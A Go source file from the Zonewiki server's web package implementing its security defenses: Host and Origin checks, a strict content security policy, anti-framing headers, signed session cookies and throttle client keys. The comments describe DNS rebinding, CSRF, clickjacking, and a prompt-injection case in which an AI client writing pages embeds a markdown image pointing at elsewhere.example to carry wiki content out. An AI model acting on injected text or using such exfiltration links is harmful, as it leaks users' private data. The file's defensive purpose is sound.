// How Zonewiki protects the wiki (docs/spec/security.md): the Host and Origin
// checks, the login gate and its session cookie, the page policy, and what
// a client told to wait by a throttle (throttle.go) reads.

package web

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"slices"
	"strconv"
	"strings"
	"time"
	"zonewiki/internal/asker"
	"zonewiki/internal/oplog"
	"zonewiki/internal/people"
	"zonewiki/internal/store"
	"zonewiki/internal/wiki"
)

// DNS rebinding: a page on evil.example whose name later resolves to
// 127.0.0.1 reaches Zonewiki with "Host: evil.example". Only localhost, and the
// names in the hosts setting (a reverse proxy's public name), get in, at
// any port (--addr). ZONE_ALLOW_REMOTE without hosts lets in any IP
// address too (LAN access by IP, nothing to set up): rebinding needs a
// name its attacker controls, and an address can't be rebound; nor can a
// name in .internal, which is never handed out (an assistant in a
// container reaches Zonewiki as host.containers.internal). Any other name
// (nas.local, the machine's) then goes in hosts; the refusal says so.
func (sv *Server) hostAllowed(host string) bool {
	hosts := sv.wk.Store.Settings().Hosts
	name := people.HostName(host)
	if slices.Contains(people.LocalHosts(), name) || hosts[name] {
		return true
	}
	if sv.wk.Store.Cfg.AllowRemote && len(hosts) == 0 {
		_, err := netip.ParseAddr(strings.TrimSuffix(strings.TrimPrefix(name, "["), "]"))
		return err == nil || strings.HasSuffix(name, ".internal")
	}
	return false
}

// hostRefused: what a request whose Host isn't let in is answered (400),
// and the log is told, once a name (the first hostsLogMax): the name to
// put in the hosts setting if it is one of the wiki's.
func (sv *Server) hostRefused(w http.ResponseWriter, host string) {
	name := people.HostName(host)
	sv.refusedHosts.Lock()
	if !sv.refusedHosts.seen[name] && len(sv.refusedHosts.seen) < hostsLogMax {
		sv.refusedHosts.seen[name] = true
		oplog.Logf("refused a request for host %q: if Zonewiki is reached by that name, add it to hosts in .zone/config (zonewiki config set hosts %s, with the names it has, comma-separated)", name, name)
	}
	sv.refusedHosts.Unlock()
	http.Error(w, "Bad Request: Zonewiki isn't reached by the name "+strconv.Quote(name)+
		". If it is this wiki's, an admin adds it to hosts in the wiki's settings file (zonewiki config set hosts …).", http.StatusBadRequest)
}

const hostsLogMax = 20

// Cross-site request forgery: without it, any page open in the browser could
// post a form to http://localhost:5080/delete/<page> (or /edit, or the tasks
// API, which takes text/plain bodies without a CORS preflight), and the Host
// check passes because the Host really is localhost. Browsers send Origin on
// every cross-site POST, so a write whose Origin names another site, or is
// "null" (a sandboxed iframe), is refused. Zonewiki's own forms, fetches and the
// pagehide beacon are same-origin; tools like curl send no Origin. Over https
// (isHTTPS) the Origin must be https too, so a page on http:// of the same
// host, which a network attacker may serve, can't write; over plain http only
// the host and port are compared, as a proxy that ends TLS without passing
// X-Forwarded-Proto makes an https request read as http.
func crossSite(r *http.Request) bool {
	switch r.Method {
	case "POST", "PUT", "PATCH", "DELETE":
	default:
		return false
	}
	origins, sent := r.Header["Origin"]
	if !sent {
		return false
	}
	origin := origins[0]
	if origin == "null" {
		return true
	}
	u, err := url.Parse(origin)
	return err != nil || u.Host != r.Host || (isHTTPS(r) && u.Scheme != "https")
}

// isPing: the request is a link's ping (hyperlink auditing: a POST the
// browser sends, same-origin and with the session's cookie, to each URL in
// an <a ping=…> that is followed), which Zonewiki answers with nothing. The
// render renames the attribute in a page's raw HTML (pingRE in
// go/internal/render); this holds
// for one that gets past it. Browsers mark a ping by its headers and type.
func isPing(r *http.Request) bool {
	if r.Header.Get("Ping-To") != "" || r.Header.Get("Ping-From") != "" {
		return true
	}
	mt, _, _ := strings.Cut(r.Header.Get("Content-Type"), ";")
	return strings.EqualFold(strings.TrimSpace(mt), "text/ping")
}

// partRoutes: the routes that give a part of a page (an image, a sound, a
// film, a frame's document, a font, a style, a script, the home-screen
// app's manifest and icons): the browser code, the uploads at each of
// their addresses, and the manual's screenshots. A request for a part gets
// nothing from any other route, before its code runs (partOfPage), so a
// new route is closed to them until it is listed here. A route here must
// change nothing and keep nothing of who asked beyond what every signed-in
// request does (checks: the session renewed, the user active): any page
// can have its reader's browser ask it.
var partRoutes = map[string]bool{
	"GET /public/{path...}":  true,
	"GET /_assets/{path...}": true, "GET /spaces/{space}/_assets/{file}": true, "GET /spaces/{space}/{sub}/_assets/{file}": true,
	"GET /_tasks/files/{task}/_assets/{file}": true,
	"GET /uploads/main/{file}":                true, "GET /uploads/{path...}": true,
	"GET /help/screenshots/{file}":   true,
	"GET /share/{token}/file/{name}": true, // to who has the link, a file its page shows
}

const partRefused = "Not something a page can load as a part of it"

// partOfPage: the browser asks for something to put into a page (an <img>,
// a url() in a style, a frame …; Sec-Fetch-Dest), not for a page to open
// (document) or for a script's fetch (empty). A page's writer chooses such
// an address, the reader's browser sends it with their session, and no
// click is needed; a page's CSS can even send it only if the reader's view
// holds a certain name. So it may do nothing a writer could see or a
// reader would miss: a GET of a space's address makes the space's home, a
// page's marks its news read. Any other word is taken for a part, those
// the standard gets later too. A client that isn't a browser, an older
// browser, and any browser over plain http:// but on localhost send no
// such header: nothing is known of theirs, and they are let through.
func partOfPage(r *http.Request) bool {
	switch r.Header.Get("Sec-Fetch-Dest") {
	case "", "document", "empty":
		return false
	}
	return true
}

// opensByItself: an upload is asked for to be opened, not to be shown in a
// page: what sharing mode hides of a folder not for sharing. Only what is
// known to go into a page (or to a script, whose page is open) is taken for
// a part, so any other word hides, unlike partOfPage's. Where the browser
// doesn't say (plain http:// but on localhost, an older one) its Accept
// does: text/html is in that of a page opened, and of a frame, which so
// stays empty there; a Download link of Chromium's sends none. Pictures,
// sound and film come without it, as does whatever says only */*.
func opensByItself(r *http.Request) bool {
	switch r.Header.Get("Sec-Fetch-Dest") {
	case "image", "audio", "video", "track", "iframe", "frame", "embed", "object", "empty":
		return false
	case "":
		accept := strings.ToLower(strings.Join(r.Header.Values("Accept"), ","))
		return strings.TrimSpace(accept) == "" || strings.Contains(accept, "text/html")
	}
	return true
}

// byScript: a script's fetch asks, not someone opening a page, as far as
// the browser says so (partOfPage: over plain http it doesn't).
func byScript(r *http.Request) bool { return r.Header.Get("Sec-Fetch-Dest") == "empty" }

// What a page may run and load. Pages render their raw HTML as written, and
// pages are also written by AI clients (MCP), which may have read a prompt
// injection: a <script>, an onerror= or a javascript: link in a page would
// run with the user's session and could read and rewrite the whole wiki. So
// only Zonewiki's own script files run (script-src 'self'; Zonewiki has no inline
// scripts or handlers), no plugins, no <base> that re-points those files, no
// form that posts elsewhere.
//
// And a page loads nothing from other hosts: an image, a frame, a
// stylesheet or a font there is a request the page's writer addresses, and
// so a way to send the wiki away without any script: an assistant told to
// (by text it read) writes ![](https://elsewhere.example/?what-it-read)
// and the reader's browser delivers it; a frame from elsewhere shows a
// sign-in form that isn't Zonewiki's. So everything comes from Zonewiki itself
// (default-src 'self'), images, media and fonts also from data: (pasted
// in), styles also inline (a page's own, KaTeX's, Mermaid's: they load
// nothing, as their url()s are images). The external-content setting names
// hosts images, media and frames may come from all the same ("*": any,
// as before). Links stay: following one is the reader's doing.
//
// Clickjacking: a site could load Zonewiki invisibly in a frame and trick a
// signed-in user into clicking Delete or Commit; and so could one of Zonewiki's
// own pages, whose raw HTML may hold an <iframe> and inline styles (a
// transparent /admin or /changes over a decoy). So no response of Zonewiki's
// may be framed (frame-ancestors 'none'), but an upload, which a page may
// show in an <iframe> (a PDF): it marks itself framable by Zonewiki
// (frameableBySelf). A response with its own policy (an SVG upload's)
// keeps it and gets only frame-ancestors added.
func pageCSP(s *wiki.Settings) string {
	external := ""
	if len(s.External) > 0 {
		external = " " + strings.Join(s.External, " ")
	}
	return "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; " +
		"img-src 'self' data: blob:" + external + "; media-src 'self' data: blob:" + external + "; " +
		"frame-src 'self'" + external + "; font-src 'self' data:; connect-src 'self'; " +
		"object-src 'none'; base-uri 'self'; form-action 'self'"
}

// frameableBySelf: the response may be framed by Zonewiki's own pages (an
// upload's, shown in a page's <iframe>); contentPolicy reads the mark.
func frameableBySelf(h http.Header) { h.Set("X-Frame-Options", "SAMEORIGIN") }

func (sv *Server) contentPolicy(h http.Header) {
	ancestors := "'none'"
	if h.Get("X-Frame-Options") == "SAMEORIGIN" { // frameableBySelf
		ancestors = "'self'"
	} else {
		h.Set("X-Frame-Options", "DENY") // browsers without CSP
	}
	csp := h.Get("Content-Security-Policy")
	if csp == "" {
		h.Set("Content-Security-Policy", pageCSP(sv.wk.Store.Settings())+"; frame-ancestors "+ancestors)
	} else if !strings.Contains(csp, "frame-ancestors") {
		h.Set("Content-Security-Policy", csp+"; frame-ancestors "+ancestors)
	}
	// A JSON or text response is never run as a script (<script src=…>).
	h.Set("X-Content-Type-Options", "nosniff")
	// What a page does load from elsewhere (external-content) isn't told
	// which page asked.
	if h.Get("Referrer-Policy") == "" {
		h.Set("Referrer-Policy", "same-origin")
	}
	// Nor does the browser look up the host names a page links to before
	// they are followed (Chromium may, on plain http): the name asked for
	// can carry what the page's writer wants sent, as <link
	// rel=dns-prefetch> could (the renderer's defusedTagRE).
	h.Set("X-DNS-Prefetch-Control", "off")
	if strings.Contains(h.Get("Content-Type"), "text/html") {
		h.Set("Cache-Control", "no-store")
	}
}

// isHTTPS: the browser's connection is HTTPS, Zonewiki's own (rare) or a
// reverse proxy's, which says so in X-Forwarded-Proto.
func isHTTPS(r *http.Request) bool {
	proto, _, _ := strings.Cut(r.Header.Get("X-Forwarded-Proto"), ",")
	return r.TLS != nil || strings.ToLower(strings.TrimSpace(proto)) == "https"
}

// The login session: a cookie signed with the secret key, valid for 30 days
// and renewed as it is used. It says who signed in, their name, and carries a
// stamp of the password it was signed in with (passwordStamp), so a new
// password ends every session of the old one, and an id that stays the same
// as it is renewed, so signing out ends it wherever a copy of the cookie is
// (signout.go).
const sessionLifetime = 30 * 24 * time.Hour

// hostCookieName: what this host's cookie name (the session, the
// preference cookies) is called for r's scheme: over https __Host-<name>,
// which a browser takes only from a secure origin of this host, with
// Secure, Path=/ and no Domain, so a page on http:// of the host or a
// sibling subdomain can't plant one of its own; over http name. Each scheme
// reads only its own name: a fallback to the other would let the planted
// one in again (sharingOn's, which can only turn sharing on, is the one
// exception).
func hostCookieName(r *http.Request, name string) string {
	return cookieNameFor(isHTTPS(r), name)
}

// cookieNameFor: hostCookieName's, for a scheme already read (https).
func cookieNameFor(https bool, name string) string {
	if https {
		return "__Host-" + name
	}
	return name
}

// sessionCookieName: the session cookie's name for r's scheme (hostCookieName).
func sessionCookieName(r *http.Request) string {
	return hostCookieName(r, "session")
}

type session struct {
	Auth   bool   `json:"auth"`
	Issued int64  `json:"iat"`
	User   string `json:"user,omitempty"`
	Pw     string `json:"pw"`
	ID     string `json:"id,omitempty"`
}

// passwordStamp: what a session of user holds of their password: a MAC of
// its hash, which has a salt of its own, so even the same password set again
// makes a new one; for a name that is no user's, one no password has.
func (sv *Server) passwordStamp(s *wiki.Settings, user string) string {
	hash := ""
	if u := s.Users[user]; u != nil {
		hash = u.PasswordHash
	}
	return sv.stampOf(hash)
}

func (sv *Server) stampOf(hash string) string { return people.PasswordStamp(sv.wk.SessionKey, hash) }

func (sv *Server) sign(payload string) string {
	m := hmac.New(sha256.New, sv.wk.SessionKey)
	m.Write([]byte(payload))
	return base64.RawURLEncoding.EncodeToString(m.Sum(nil))
}

// readSession: the session of the request's cookie, if Zonewiki signed it. A
// session without an id is none: it couldn't be signed out.
func (sv *Server) readSession(r *http.Request) (s session, ok bool) {
	c, err := r.Cookie(sessionCookieName(r))
	if err != nil {
		return s, false
	}
	payload, sig, found := strings.Cut(c.Value, ".")
	if !found || !hmac.Equal([]byte(sig), []byte(sv.sign(payload))) {
		return s, false
	}
	raw, err := base64.RawURLEncoding.DecodeString(payload)
	if err != nil || json.Unmarshal(raw, &s) != nil || !s.Auth || s.ID == "" {
		return s, false
	}
	return s, true
}

// signedIn: the request carries a valid session cookie, user is who it
// belongs to; renew says it is old enough (a day) to be given a fresh one.
// The session must name one of the wiki's users, not disabled, so a user
// taken out of the settings or disabled is signed out at once, and on a wiki
// without users no session holds; a changed password signs out the sessions of the old one; and a session signed
// out is over, whoever holds a copy of its cookie. All of it is judged
// under set, the one set of settings its caller goes on with. err: all of
// it holds, but whether it was signed out can't be told: not signed in, and
// refused as such (sessionUntold), never taken for a request without one.
func (sv *Server) signedIn(set *wiki.Settings, r *http.Request) (user string, ok, renew bool, err error) {
	s, ok := sv.readSession(r)
	if !ok {
		return "", false, false, nil
	}
	if u := set.Users[s.User]; u == nil || u.Disabled {
		return "", false, false, nil
	}
	ok, renew, err = sv.sessionHolds(s, sv.passwordStamp(set, s.User))
	if !ok {
		return "", false, false, err
	}
	return s.User, true, renew, nil
}

// sessionHolds: signedIn's checks of a session whoever it names: made
// with the password whose stamp is stamp, within its lifetime, not signed
// out; renew and err as signedIn's.
func (sv *Server) sessionHolds(s session, stamp string) (ok, renew bool, err error) {
	age := sv.wk.Store.Now().Sub(time.Unix(s.Issued, 0))
	if !hmac.Equal([]byte(s.Pw), []byte(stamp)) || age >= sessionLifetime {
		return false, false, nil
	}
	if out, err := sv.isSignedOut(s.ID); out || err != nil {
		return false, false, err
	}
	return true, age > 24*time.Hour, nil
}

// The cookie is Secure (HTTPS only) when the request came over HTTPS, so
// behind an HTTPS proxy the browser never sends it in the clear; over plain
// http (localhost, the LAN) it still works. A client faking the header only
// gets a cookie its own http requests leave out.
func (sv *Server) setSession(w http.ResponseWriter, r *http.Request, user string) {
	sv.setSessionHash(w, r, user, "")
}

// setSessionHash: setSession with the password's hash given: the one a
// welcome link or the first login set, or the one a login was checked against, so
// a password changed meanwhile doesn't sign in with the one before; "": the
// user's hash as the settings have it.
func (sv *Server) setSessionHash(w http.ResponseWriter, r *http.Request, user, hash string) {
	stamp := sv.passwordStamp(sv.wk.Store.Settings(), user)
	if hash != "" {
		stamp = sv.stampOf(hash)
	}
	sv.writeSession(w, r, session{User: user, Pw: stamp, ID: store.NewToken()[:16]})
	forgetRemembered(w, r) // whoever had the browser before may not be this user
	sv.wk.Store.CountUsage(func(d *store.UsageDay) { d.Logins++ })
}

// renewSession: the request's session with a new date, still the same one.
func (sv *Server) renewSession(w http.ResponseWriter, r *http.Request) {
	if s, ok := sv.readSession(r); ok {
		sv.writeSession(w, r, s)
	}
}

func (sv *Server) writeSession(w http.ResponseWriter, r *http.Request, s session) {
	s.Auth, s.Issued = true, sv.wk.Store.Now().Unix()
	raw, _ := json.Marshal(s)
	payload := base64.RawURLEncoding.EncodeToString(raw)
	http.SetCookie(w, &http.Cookie{
		Name: sessionCookieName(r), Value: payload + "." + sv.sign(payload), Path: "/",
		Expires: sv.wk.Store.Now().Add(sessionLifetime), HttpOnly: true, Secure: isHTTPS(r),
		SameSite: http.SameSiteLaxMode,
	})
}

// Who asks with a request (asker): the checks put the session's user, /mcp
// and the file routes their token's, into the request's context. A session
// is its user with all they may; a token's asker is what tokenAsker
// made of it, with whatever its connection was given less. The zero asker:
// none signed in.
type askerKey struct{}

// letIn: user, let in under the settings s (Asker.Since): the set they were
// just judged by, the session, token or ticket alike, never one read again,
// which a change may have made another. Every asker a request gets is made
// through it (TestAskersAreMadeInFewPlaces).
func letIn(s *wiki.Settings, user asker.Asker) asker.Asker {
	user.Since = s
	return user
}

// letInByToken: letIn for who asks with a token: an MCP token, one that
// only reads, a connection's or an upload ticket (Asker.ByToken). Every
// token's asker is made here, asked again under the lock too (askedAgain):
// one made with letIn would write what only a signed-in browser may.
func letInByToken(s *wiki.Settings, user asker.Asker) asker.Asker {
	user.ByToken = true
	return letIn(s, user)
}

// viaKey: the name of the connection a request came through, as its client
// gave it ("" for none: a session, an MCP token), for what it writes
// (mcpMark).
type viaKey struct{}

// withAsker: r as asked by user, through the connection called via.
func withAsker(r *http.Request, user asker.Asker, via string) *http.Request {
	ctx := context.WithValue(r.Context(), askerKey{}, user)
	if via != "" {
		ctx = context.WithValue(ctx, viaKey{}, via)
	}
	return r.WithContext(ctx)
}

// userOf: who asks with the request r (r nil: Zonewiki itself).
func userOf(r *http.Request) asker.Asker {
	if r == nil {
		return asker.Asker{}
	}
	user, _ := r.Context().Value(askerKey{}).(asker.Asker)
	return user
}

// viaOf: the name of the connection r came through, "" for none.
func viaOf(r *http.Request) string {
	via, _ := r.Context().Value(viaKey{}).(string)
	return via
}

func clearSession(w http.ResponseWriter, r *http.Request) {
	clearCookie(w, isHTTPS(r), sessionCookieName(r))
	forgetRemembered(w, r)
}

// clientKey is who is guessing, for the throttle: the client's address.
// Behind a reverse proxy every request comes from the proxy, so a trusted
// one (trusted-proxies in the settings file; unset: loopback) names the
// client in X-Forwarded-For: the last entry not itself a trusted proxy,
// which a proxy appended (entries before it are the client's to make up),
// its address without a port; an entry that is no address counts as the
// hop that appended it. Every X-Forwarded-For line counts, in order, as
// one list: a proxy that adds a line of its own (HAProxy's forwardfor)
// leaves the client's line first, and the first alone would let a
// client pick a new key with every guess.
// Anyone else's X-Forwarded-For is ignored: a client on the LAN could
// otherwise send a new one with every guess and never be throttled.
// On a Unix socket (--addr unix:PATH) the peer is the proxy, whatever
// trusted-proxies says: it has no address for the setting to name, and only
// what is on this machine and may reach the socket connects. Without the
// header it counts as localhost.
func (sv *Server) clientKey(r *http.Request) string { return network(sv.clientAddr(r)) }

// network: an address as the throttle counts it: an IPv6 address by its
// /64, the network a client is given and may take any address of (each a
// client of its own otherwise, with five more tries); anything else as it is.
func network(key string) string {
	if addr, err := netip.ParseAddr(key); err == nil && addr.Is6() && !addr.Is4In6() {
		if p, err := addr.WithZone("").Prefix(64); err == nil {
			return p.String()
		}
	}
	return key
}

// clientAddr: the client's address (clientKey).
func (sv *Server) clientAddr(r *http.Request) string {
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		host = r.RemoteAddr
	}
	if OnSocket {
		host = "127.0.0.1"
	}
	header := strings.Join(r.Header.Values("X-Forwarded-For"), ",")
	peer, err := netip.ParseAddr(host)
	if err != nil || header == "" {
		return host
	}
	if !OnSocket && !sv.trustedProxy(peer) {
		sv.untrustedForwarder(peer)
		return host
	}
	key := host
	parts := strings.Split(header, ",")
	for i := len(parts) - 1; i >= 0; i-- {
		a := strings.TrimSpace(parts[i])
		if a == "" {
			continue
		}
		addr, ok := forwardedAddr(a)
		if !ok {
			// No address ("unknown", a name): the hop before couldn't say
			// who its client was, and what is left of the header is the
			// client's to make up. Counted as that hop.
			break
		}
		key = addr.String()
		if !sv.trustedProxy(addr) {
			break
		}
	}
	return key
}

// forwardedAddr: the address an X-Forwarded-For entry names, with or
// without a port ("203.0.113.9:4711", "[2001:db8::1]:4711"): a port would
// make each connection a client of its own. ok false for what is no
// address.
func forwardedAddr(entry string) (netip.Addr, bool) {
	if addr, err := netip.ParseAddr(strings.TrimSuffix(strings.TrimPrefix(entry, "["), "]")); err == nil {
		return addr.WithZone("").Unmap(), true
	}
	if ap, err := netip.ParseAddrPort(entry); err == nil {
		return ap.Addr().WithZone("").Unmap(), true
	}
	return netip.Addr{}, false
}

// trustedProxy: addr is a proxy whose X-Forwarded-For counts.
func (sv *Server) trustedProxy(addr netip.Addr) bool {
	addr = addr.Unmap()
	for _, p := range sv.wk.Store.Settings().TrustedProxies {
		if p.Contains(addr) {
			return true
		}
	}
	return false
}

// untrustedForwarder: a peer not in trusted-proxies sent X-Forwarded-For;
// one on a private network is likely a reverse proxy left out, so the log
// says, once, how to trust it (its clients count as one meanwhile).
func (sv *Server) untrustedForwarder(peer netip.Addr) {
	if !peer.IsPrivate() && !peer.IsLoopback() {
		return
	}
	sv.forwarders.Lock()
	defer sv.forwarders.Unlock()
	if sv.forwarders.seen[peer] || len(sv.forwarders.seen) > 100 {
		return
	}
	sv.forwarders.seen[peer] = true
	oplog.Logf("requests from %s carry X-Forwarded-For, which Zonewiki ignores from it: if %s is your reverse proxy, "+
		"add it to trusted-proxies in %s (zonewiki config set trusted-proxies %s), so its clients are told apart "+
		"when wrong passwords are throttled", peer, peer, people.ConfigName(), peer)
}

func waitMessage(d time.Duration) string {
	minutes := max(1, int(math.RoundToEven(d.Seconds()/60)))
	s := ""
	if minutes > 1 {
		s = "s"
	}
	return fmt.Sprintf("Too many wrong attempts. Try again in %d minute%s.", minutes, s)
}
